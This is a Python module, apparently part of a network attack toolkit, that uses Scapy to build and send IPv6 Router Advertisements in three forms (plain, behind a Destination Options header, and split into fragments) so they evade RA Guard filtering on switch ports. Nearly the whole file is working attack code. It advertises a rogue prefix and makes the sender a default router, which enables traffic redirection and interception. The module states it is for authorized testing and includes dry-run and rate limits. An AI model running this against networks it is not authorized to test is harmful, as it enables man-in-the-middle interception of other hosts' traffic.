"""IPv6 RA Guard evasion: send the same Router Advertisement in forms a filter may not parse.

RA Guard (RFC 6105) runs on switch ports and drops Router Advertisements from untrusted ports. To
find the ICMPv6 type, the filter must walk the IPv6 extension headers and reassemble fragments. A
form the filter does not walk can pass it, while a host that does parse the packet still processes
the advertisement (RFC 8200 allows Destination Options before the upper-layer header, and a fragment
header carries the rest of the packet).

This module sends one Router Advertisement, the same content in each form the operator chooses:

  plain       the advertisement without extension headers (control: any filter should see it)
  ext-header  a Destination Options extension header before ICMPv6
  fragmented  the advertisement split into two IPv6 fragments, the ICMPv6 header in the first

The ICMPv6 checksum is computed over the whole advertisement before the fragmented form is cut,
so a host that reassembles the packet accepts it. The module does not read the switch's filter and
does not decide whether a passing form is a finding.

Intended only for networks you own or are explicitly authorized to test.
"""

from __future__ import annotations

import threading
from collections.abc import Callable
from dataclasses import dataclass, field, replace
from typing import Any

from scapy.all import Ether, Raw, sendp
from scapy.layers.inet6 import (
    ICMPv6ND_RA,
    ICMPv6NDOptPrefixInfo,
    ICMPv6NDOptSrcLLAddr,
    IPv6,
    IPv6ExtHdrDestOpt,
    IPv6ExtHdrFragment,
)
from scapy.packet import Packet

from macabre.attacks.common import normalize_unicast_mac
from macabre.attacks.rogue_router_advertisement import (
    ALL_NODES_IP,
    ALL_NODES_MAC,
    MAX_ROUTER_LIFETIME,
    link_local_from_mac,
    validate_prefix,
)

FORMS = ("plain", "ext-header", "fragmented")
FRAGMENT_CHUNK = 8          # bytes per fragment unit (fragment offsets count 8-byte blocks)
NEXT_ICMPV6 = 58
NEXT_FRAGMENT = 44
NEXT_DEST_OPTS = 60
MAX_FRAMES_PER_FORM = 10
MIN_INTERVAL = 0.2  # seconds


@dataclass(frozen=True)
class RaGuardEvasionConfig:
    iface: str                          # attacker interface, on the port under test
    source_mac: str                     # the advertised router's MAC (required)
    prefix: str = "2001:db8:bad::/64"   # the /64 advertised for SLAAC
    router_lifetime: int = 1800         # seconds this host is a default router
    forms: tuple[str, ...] = FORMS      # which forms to send, in order
    frames_per_form: int = 1            # advertisements sent for each form
    interval: float = 0.5               # seconds between advertisements
    dry_run: bool = False               # build advertisements but do not send them

    def __post_init__(self) -> None:
        normalize_unicast_mac(self.source_mac)
        validate_prefix(self.prefix)
        if not 1 <= self.router_lifetime <= MAX_ROUTER_LIFETIME:
            raise ValueError(f"Router lifetime must be between 1 and {MAX_ROUTER_LIFETIME} seconds.")
        if not self.forms:
            raise ValueError("Choose at least one form.")
        unknown = [name for name in self.forms if name not in FORMS]
        if unknown:
            raise ValueError(f"Unknown form: {', '.join(unknown)}.")
        if not 1 <= self.frames_per_form <= MAX_FRAMES_PER_FORM:
            raise ValueError(f"Frames per form must be between 1 and {MAX_FRAMES_PER_FORM}.")
        if self.interval < MIN_INTERVAL:
            raise ValueError(f"Interval must be at least {MIN_INTERVAL} s.")


@dataclass
class RaGuardEvasionStats:
    sent: dict[str, int] = field(default_factory=dict)
    status: str = ""


def _advertisement(config: RaGuardEvasionConfig, source: str) -> Packet:
    """The advertisement's ICMPv6 part with the checksum already computed over the whole packet."""
    network = validate_prefix(config.prefix)
    return (
        IPv6(src=link_local_from_mac(source), dst=ALL_NODES_IP, hlim=255)
        / ICMPv6ND_RA(routerlifetime=config.router_lifetime, reachabletime=0, retranstimer=0)
        / ICMPv6NDOptSrcLLAddr(lladdr=source)
        / ICMPv6NDOptPrefixInfo(
            prefixlen=64, L=1, A=1, validlifetime=86400, preferredlifetime=14400,
            prefix=str(network.network_address),
        )
    )


def build_form(config: RaGuardEvasionConfig, form: str) -> list[Packet]:
    """The frames for one form: one Ethernet frame, or two for the fragmented form."""
    if form not in FORMS:
        raise ValueError(f"Unknown form: {form}.")
    source = normalize_unicast_mac(config.source_mac)
    ether = Ether(src=source, dst=ALL_NODES_MAC)
    ra = _advertisement(config, source)

    if form == "plain":
        return [ether / ra]

    if form == "ext-header":
        return [ether / IPv6(src=ra[IPv6].src, dst=ALL_NODES_IP, hlim=255, nh=NEXT_DEST_OPTS)
                / IPv6ExtHdrDestOpt(nh=NEXT_ICMPV6) / ra[ICMPv6ND_RA:]]

    # fragmented: compute the ICMPv6 bytes on the whole packet, then cut them into fragments
    whole = bytes(ra)
    icmpv6 = whole[40:]  # the IPv6 header is 40 bytes; the rest is ICMPv6 with its checksum
    first, rest = icmpv6[:FRAGMENT_CHUNK], icmpv6[FRAGMENT_CHUNK:]
    fragment_id = 0x5A5A5A5A
    return [
        ether / IPv6(src=ra[IPv6].src, dst=ALL_NODES_IP, hlim=255, nh=NEXT_FRAGMENT)
        / IPv6ExtHdrFragment(nh=NEXT_ICMPV6, offset=0, m=1, id=fragment_id) / Raw(first),
        ether / IPv6(src=ra[IPv6].src, dst=ALL_NODES_IP, hlim=255, nh=NEXT_FRAGMENT)
        / IPv6ExtHdrFragment(nh=NEXT_ICMPV6, offset=FRAGMENT_CHUNK // 8, m=0, id=fragment_id) / Raw(rest),
    ]


def run_ra_guard_evasion(
    config: RaGuardEvasionConfig,
    stop_event: threading.Event,
    on_progress: Callable[[RaGuardEvasionStats], None],
    send: Callable[..., Any] | None = None,
) -> RaGuardEvasionStats:
    """Send each form `frames_per_form` times, in the order given, one frame every `interval` seconds."""
    send = send or sendp

    if config.dry_run:
        stats = RaGuardEvasionStats(
            status=(
                f"Dry run: would send {config.frames_per_form} advertisement(s) in each form: "
                f"{', '.join(config.forms)}. Nothing sent."
            ),
        )
        on_progress(replace(stats))
        return stats

    stats = RaGuardEvasionStats(sent={form: 0 for form in config.forms})
    for form in config.forms:
        frames = build_form(config, form)
        for _ in range(config.frames_per_form):
            if stop_event.is_set():
                return stats
            for frame in frames:
                send(frame, iface=config.iface, verbose=False)
            stats.sent[form] += 1
            on_progress(replace(stats, sent=dict(stats.sent)))
            if stop_event.wait(config.interval):
                return stats
    return stats
